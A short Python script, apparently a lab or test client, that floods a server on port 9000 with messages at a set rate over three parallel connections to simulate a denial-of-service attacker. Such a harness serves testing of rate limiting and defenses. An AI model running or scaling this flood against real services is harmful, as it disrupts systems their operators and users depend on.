# attacker_client.py
# Simulates an attacker that floods the server with many messages (high rate)
# Usage: python attacker_client.py [server_ip] [rate_per_sec] [duration_seconds]
import asyncio
import sys
import time

SERVER = sys.argv[1] if len(sys.argv) > 1 else '127.0.0.1'
RATE = int(sys.argv[2]) if len(sys.argv) > 2 else 200  # messages per second
DURATION = int(sys.argv[3]) if len(sys.argv) > 3 else 20

async def flood_one_connection():
    try:
        reader, writer = await asyncio.open_connection(SERVER, 9000)
    except Exception as e:
        print("conn failed:", e)
        return
    interval = 1.0 / RATE
    end = time.time() + DURATION
    count = 0
    while time.time() < end:
        msg = f"attack-{time.time()}-{count}\n"
        try:
            writer.write(msg.encode())
            await writer.drain()
        except Exception:
            break
        count += 1
        await asyncio.sleep(interval)
    try:
        writer.close()
        await writer.wait_closed()
    except:
        pass

async def main():
    # flood using multiple parallel connections for larger effect
    tasks = [asyncio.create_task(flood_one_connection()) for _ in range(3)]
    await asyncio.gather(*tasks)

if __name__ == '__main__':
    asyncio.run(main())
